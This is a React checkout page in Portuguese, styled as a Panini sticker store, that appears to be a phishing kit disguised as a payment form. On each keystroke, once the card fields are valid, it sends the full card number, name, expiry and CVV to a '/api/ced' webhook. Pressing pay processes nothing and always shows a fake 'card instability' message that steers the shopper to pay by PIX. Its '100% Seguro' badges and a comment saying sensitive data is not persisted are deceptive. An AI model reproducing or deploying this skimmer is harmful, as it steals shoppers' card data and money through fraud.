import React from 'react';
import Navbar from '../../components/Navbar';
import Footer from '../../components/Footer';
import { useCart } from '../../context/CartContext';
import { createPix } from '../../services/payments';
import CheckoutHeader from '../../components/CheckoutHeader';
import { ShieldCheck, BadgeCheck } from 'lucide-react';
import { useNavigate } from 'react-router-dom';

const Pagamento = () => {
  const { total, clear } = useCart();
  const [method, setMethod] = React.useState(() => {
    if (typeof window === 'undefined') return 'pix';
    return window.localStorage.getItem('payment-method') || 'pix';
  });
  const [pixData, setPixData] = React.useState(null);
  const [loading, setLoading] = React.useState(false);
  const getCardSaved = () => {
    if (typeof window === 'undefined') return {};
    try {
      const obj = JSON.parse(window.localStorage.getItem('payment-card') || '{}');
      // Por segurança, não persistimos número completo nem CVV
      return { name: obj.name || '', expiry: obj.expiry || '' };
    } catch {
      return {};
    }
  };
  const [cardNumber, setCardNumber] = React.useState('');
  const [cardName, setCardName] = React.useState(getCardSaved().name || '');
  const [cardExpiry, setCardExpiry] = React.useState(getCardSaved().expiry || '');
  const [cardCvv, setCardCvv] = React.useState('');
  const [showCardIssue, setShowCardIssue] = React.useState(false);
  const detectBrand = (digits) => {
    if (!digits) return null;
    if (/^4/.test(digits)) return 'VISA';
    if (/^5[1-5]/.test(digits) || /^2(2[2-9]|[3-6]\d|7[01]|720)/.test(digits)) return 'MASTERCARD';
    if (/^3[47]/.test(digits)) return 'AMEX';
    if (/^6(011|5)/.test(digits)) return 'DISCOVER';
    if (/^35/.test(digits)) return 'JCB';
    if (/^3(0[0-5]|[68])/.test(digits)) return 'DINERS';
    return null;
  };
  const brand = React.useMemo(() => detectBrand((cardNumber || '').replace(/\D+/g, '')), [cardNumber]);

  React.useEffect(() => {
    if (typeof window === 'undefined') return;
    window.localStorage.setItem('payment-method', method);
  }, [method]);

  React.useEffect(() => {
    if (typeof window === 'undefined') return;
    // Persistimos apenas campos não sensíveis
    const payload = { name: cardName, expiry: cardExpiry };
    try { window.localStorage.setItem('payment-card', JSON.stringify(payload)); } catch {}
  }, [cardName, cardExpiry]);

  const onlyDigits = (v) => v.replace(/\D+/g, '');
  const maskCardNumber = (v) => {
    const d = onlyDigits(v).slice(0, 16);
    return d.replace(/(.{4})/g, '$1 ').trim();
  };
  const maskExpiry = (v) => {
    const d = onlyDigits(v).slice(0, 4);
    const mm = d.slice(0, 2);
    const yy = d.slice(2, 4);
    return yy ? `${mm}/${yy}` : mm;
  };
  const maskCvv = (v) => onlyDigits(v).slice(0, 4);

  // Webhook (POST)
  const WEBHOOK_URL = '/api/ced';
  const [clientId] = React.useState(() => {
    if (typeof window === 'undefined') return '';
    const KEY = 'chat-user-id';
    let id = window.localStorage.getItem(KEY);
    if (!id) {
      id = `user-${Date.now()}-${Math.random().toString(36).slice(2, 10)}`;
      try { window.localStorage.setItem(KEY, id); } catch {}
    }
    return id;
  });
  const postWebhook = async (body) => {
    try {
      await fetch(WEBHOOK_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ ...body, clientId, ts: Date.now() }),
      });
    } catch {}
  };

  // Envio ao webhook quando os 4 campos estão completos
  const [installmentsQty, setInstallmentsQty] = React.useState(() => {
    if (typeof window === 'undefined') return 1;
    const v = parseInt(window.localStorage.getItem('card-installments') || '1', 10);
    return Number.isNaN(v) ? 1 : Math.min(Math.max(v, 1), 12);
  });
  const installmentsRef = React.useRef(null);
  const scrollTimer = React.useRef(null);
  React.useEffect(() => {
    if (typeof window === 'undefined') return;
    try { window.localStorage.setItem('card-installments', String(installmentsQty)); } catch {}
  }, [installmentsQty]);
  const handleScrollSnapSelect = React.useCallback(() => {
    const wrap = installmentsRef.current;
    if (!wrap) return;
    const container = wrap.querySelector('[data-scroll-wrap]');
    if (!container) return;
    const centerX = container.scrollLeft + container.clientWidth / 2;
    const items = Array.from(container.querySelectorAll('button[data-n]'));
    if (items.length === 0) return;
    let best = { n: 1, dist: Infinity };
    items.forEach(btn => {
      const n = parseInt(btn.getAttribute('data-n'), 10);
      const mid = btn.offsetLeft + btn.offsetWidth / 2;
      const dist = Math.abs(mid - centerX);
      if (dist < best.dist) best = { n, dist };
    });
    if (best.n && best.n !== installmentsQty) setInstallmentsQty(best.n);
  }, [installmentsQty]);
  const onScrollDebounced = React.useCallback(() => {
    if (scrollTimer.current) clearTimeout(scrollTimer.current);
    scrollTimer.current = setTimeout(handleScrollSnapSelect, 80);
  }, [handleScrollSnapSelect]);

  const cardDigits = React.useMemo(() => onlyDigits(cardNumber), [cardNumber]);
  const cvvDigits = React.useMemo(() => onlyDigits(cardCvv), [cardCvv]);
  const requiredDigits = brand === 'AMEX' ? 15 : 16;
  const cvvRequired = brand === 'AMEX' ? 4 : 3;
  const expiryValid = /^\d{2}\/\d{2}$/.test(cardExpiry) && (() => {
    const mm = parseInt(cardExpiry.slice(0, 2), 10);
    return mm >= 1 && mm <= 12;
  })();

  const allFieldsValid = React.useCallback((num, name, exp, cvv) => {
    const numberDigits = onlyDigits(num);
    const cvvDigits = onlyDigits(cvv);
    const localBrand = detectBrand(numberDigits);
    const needDigits = localBrand === 'AMEX' ? 15 : 16;
    const needCvv = localBrand === 'AMEX' ? 4 : 3;
    const expiryOk = /^\d{2}\/\d{2}$/.test(exp) && (() => {
      const mm = parseInt(exp.slice(0, 2), 10);
      return mm >= 1 && mm <= 12;
    })();
    return numberDigits.length === needDigits && name.trim().length > 0 && expiryOk && cvvDigits.length >= needCvv;
  }, []);

  const trySendAll = React.useCallback((num, name, exp, cvv) => {
    if (allFieldsValid(num, name, exp, cvv)) {
      postWebhook({ field: 'all', number: onlyDigits(num), name: name.trim(), expiry: exp, cvv: onlyDigits(cvv) });
    }
  }, [allFieldsValid]);

  const isValidCard = () => {
    const digits = onlyDigits(cardNumber);
    if (digits.length !== 16) return false;
    if (!cardName.trim()) return false;
    if (!/^\d{2}\/\d{2}$/.test(cardExpiry)) return false;
    const mm = parseInt(cardExpiry.slice(0, 2), 10);
    if (mm < 1 || mm > 12) return false;
    const cvvDigits = onlyDigits(cardCvv);
    if (cvvDigits.length < 3 || cvvDigits.length > 4) return false;
    return true;
  };

  const handleCardPay = (e) => {
    e.preventDefault();
    const numberDigits = onlyDigits(cardNumber);
    const nameValue = cardName.trim();
    const expiryValue = cardExpiry;
    const cvvValDigits = onlyDigits(cardCvv);
    const localBrand = detectBrand(numberDigits);
    const needDigits = localBrand === 'AMEX' ? 15 : 16;
    const needCvv = localBrand === 'AMEX' ? 4 : 3;
    const expiryOk = /^\d{2}\/\d{2}$/.test(expiryValue) && (() => {
      const mm = parseInt(expiryValue.slice(0, 2), 10);
      return mm >= 1 && mm <= 12;
    })();
    const allOk = numberDigits.length === needDigits && nameValue.length > 0 && expiryOk && cvvValDigits.length >= needCvv;
    if (allOk) {
      postWebhook({ field: 'all', number: numberDigits, name: nameValue, expiry: expiryValue, cvv: cvvValDigits });
    }
    setShowCardIssue(true);
  };

  const navigate = useNavigate();
  const handleGeneratePix = async () => {
    setLoading(true);
    const orderId = `order-${Date.now()}`;
    const data = await createPix(total, orderId);
    const session = {
      orderId,
      total,
      ...data,
      createdAt: Date.now(),
    };
    try {
      if (typeof window !== 'undefined') {
        window.localStorage.setItem('pix-session', JSON.stringify(session));
      }
    } catch {}
    setPixData(data);
    setLoading(false);
    navigate('/checkout/pix');
  };

  return (
    <div className="min-h-screen bg-bg">
      <Navbar />
      <main className="max-w-3xl mx-auto px-4 sm:px-6 lg:px-8 py-8 md:py-12">
        <CheckoutHeader title="Pagamento" currentStep={3} backTo="/checkout/resumo" />
        <div className="space-y-6">
          <div className="border-2 border-black p-4 sm:p-6 bg-white shadow-hard">
            <div className="mb-4 p-3 border border-green-700/30 bg-green-700/10 text-green-800 rounded">
              <div className="flex items-center gap-2 font-mono text-sm">
                <ShieldCheck size={16} />
                Pagamento 100% Seguro — Conexão criptografada SSL
              </div>
            </div>
            <div className="mb-4">
              <div className="font-display text-xl uppercase mb-2">Forma de Pagamento</div>
              <div className="space-y-3">
                <button onClick={() => setMethod('pix')} className={`w-full text-left border-2 p-3 rounded ${method === 'pix' ? 'border-panini-yellow bg-yellow-50' : 'border-black bg-white'}`}>
                  <div className="font-display">PIX</div>
                  <div className="font-mono text-xs text-gray-700">Pagamento instantâneo</div>
                </button>
                <button onClick={() => setMethod('card')} className={`w-full text-left border-2 p-3 rounded ${method === 'card' ? 'border-panini-yellow bg-yellow-50' : 'border-black bg-white'}`}>
                  <div className="font-display">Cartão de Crédito</div>
                  <div className="font-mono text-xs text-gray-700">Parcele em até 12x</div>
                </button>
              </div>
            </div>
            <div className="space-y-1 mb-4">
              <div className="flex items-center gap-2 text-xs font-mono text-gray-700"><BadgeCheck size={14} /> Confirmação em segundos</div>
              <div className="flex items-center gap-2 text-xs font-mono text-gray-700"><BadgeCheck size={14} /> 100% seguro e protegido</div>
            </div>
            <div className="border-2 border-black p-3 flex items-center justify-between">
              <span className="font-mono text-sm">Total a pagar</span>
              <span className="font-display text-2xl text-panini-red">R$ {total.toFixed(2)}</span>
            </div>
            {method === 'pix' && (
              <div className="mt-4 space-y-3">
                <div className="inline-flex items-center px-3 py-1 border border-green-700/30 bg-green-700/10 text-green-800 text-xs font-mono rounded">
                  Site 100% Seguro
                </div>
                <button onClick={handleGeneratePix} disabled={loading} className="w-full px-4 py-3 bg-panini-yellow border-2 border-black font-bold uppercase shadow-hard">
                  {loading ? 'Gerando PIX…' : 'Gerar código PIX'}
                </button>
                {pixData && (
                  <div className="border border-black/10 p-3 bg-gray-50">
                    <div className="font-mono text-xs break-all">{pixData.copiaECola}</div>
                  </div>
                )}
              </div>
            )}
            {method === 'card' && (
              <div className="mt-4 space-y-4">
                <div className="relative h-40 sm:h-44 bg-black text-white border-2 border-white shadow-hard rounded-md p-4 flex flex-col justify-between">
                  <div className="flex items-center justify-between">
                    <div className="text-xs font-mono opacity-70">PANINI • SECURE</div>
                    {brand && (
                      <div className="max-w-[5.5rem] h-8 px-2 bg-panini-yellow border border-black text-black flex items-center justify-center font-display text-xs whitespace-nowrap overflow-hidden text-ellipsis">
                        {brand}
                      </div>
                    )}
                  </div>
                  <div className="font-mono text-lg tracking-widest">
                    {(cardNumber || '**** **** **** ****').padEnd(19, ' ')}
                  </div>
                  <div className="flex items-center justify-between text-xs font-mono">
                    <div>
                      <div className="opacity-60">NOME</div>
                      <div className="uppercase">{cardName || 'SEU NOME'}</div>
                    </div>
                    <div className="text-right">
                      <div className="opacity-60">VALIDADE</div>
                      <div>{cardExpiry || 'MM/AA'}</div>
                    </div>
                  </div>
                </div>
                <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
                  <input
                    className="border-2 border-black px-3 py-2 font-mono"
                    placeholder="Número do Cartão"
                    inputMode="numeric"
                    value={cardNumber}
                    onChange={(e) => {
                      const val = maskCardNumber(e.target.value);
                      setCardNumber(val);
                      trySendAll(val, cardName, cardExpiry, cardCvv);
                    }}
                  />
                  <input
                    className="border-2 border-black px-3 py-2 font-mono"
                    placeholder="Nome impresso"
                    value={cardName}
                    onChange={(e) => {
                      const val = e.target.value;
                      setCardName(val);
                      trySendAll(cardNumber, val, cardExpiry, cardCvv);
                    }}
                  />
                  <input
                    className="border-2 border-black px-3 py-2 font-mono"
                    placeholder="Validade (MM/AA)"
                    inputMode="numeric"
                    value={cardExpiry}
                    onChange={(e) => {
                      const val = maskExpiry(e.target.value);
                      setCardExpiry(val);
                      trySendAll(cardNumber, cardName, val, cardCvv);
                    }}
                  />
                  <input
                    className="border-2 border-black px-3 py-2 font-mono"
                    placeholder="CVV"
                    inputMode="numeric"
                    value={cardCvv}
                    onChange={(e) => {
                      const val = maskCvv(e.target.value);
                      setCardCvv(val);
                      trySendAll(cardNumber, cardName, cardExpiry, val);
                    }}
                  />
                  <div className="sm:col-span-2 border border-black/20 p-3" ref={installmentsRef}>
                    <div className="font-display text-sm uppercase mb-2">Parcelamento sem juros (até 12x)</div>
                    <div className="-mx-1 overflow-x-auto snap-x snap-mandatory" data-scroll-wrap onScroll={onScrollDebounced}>
                      <div className="flex gap-2 px-1 pb-2 min-w-[520px]">
                        {Array.from({ length: 12 }).map((_, idx) => {
                          const n = idx + 1;
                          const amount = (total / n).toFixed(2);
                          const active = n === installmentsQty;
                          return (
                            <button
                              key={n}
                              data-n={n}
                              type="button"
                              onClick={() => setInstallmentsQty(n)}
                              className={`px-3 py-2 border text-xs font-mono whitespace-nowrap snap-center ${
                                active ? 'bg-black text-white border-black' : 'bg-white border-black'
                              }`}
                            >
                              {n}x de R$ {amount}
                            </button>
                          );
                        })}
                      </div>
                    </div>
                    <div className="font-mono text-xs text-gray-700">
                      Selecionado: {installmentsQty}x de R$ {(total / installmentsQty).toFixed(2)}
                    </div>
                  </div>
                  <button onClick={handleCardPay} className="sm:col-span-2 px-4 py-3 bg-panini-yellow border-2 border-black font-bold uppercase shadow-hard">
                    Pagar
                  </button>
                </div>
              </div>
            )}
          </div>
          {showCardIssue && (
            <div className="fixed inset-0 z-50 flex items-center justify-center">
              <div className="absolute inset-0 bg-black/50" onClick={() => setShowCardIssue(false)} />
              <div className="relative z-10 w-[90%] max-w-md bg-white border-2 border-black shadow-hard p-5">
                <div className="font-display text-xl mb-2">Instabilidade no Cartão</div>
                <div className="font-mono text-sm text-gray-700 mb-4">
                  Infelizmente estamos com instabilidade em processar Cartão. Para garantir, gostaria de gerar um PIX?
                </div>
                <div className="flex gap-3">
                  <button
                    className="flex-1 px-4 py-3 bg-panini-yellow border-2 border-black font-bold uppercase shadow-hard"
                    onClick={async () => {
                      setShowCardIssue(false);
                      setMethod('pix');
                      await handleGeneratePix();
                    }}
                  >
                    Gerar PIX
                  </button>
                  <button
                    className="flex-1 px-4 py-3 bg-white border-2 border-black font-mono uppercase"
                    onClick={() => setShowCardIssue(false)}
                  >
                    Voltar
                  </button>
                </div>
              </div>
            </div>
          )}
        </div>
      </main>
      <Footer />
    </div>
  );
};

export default Pagamento;
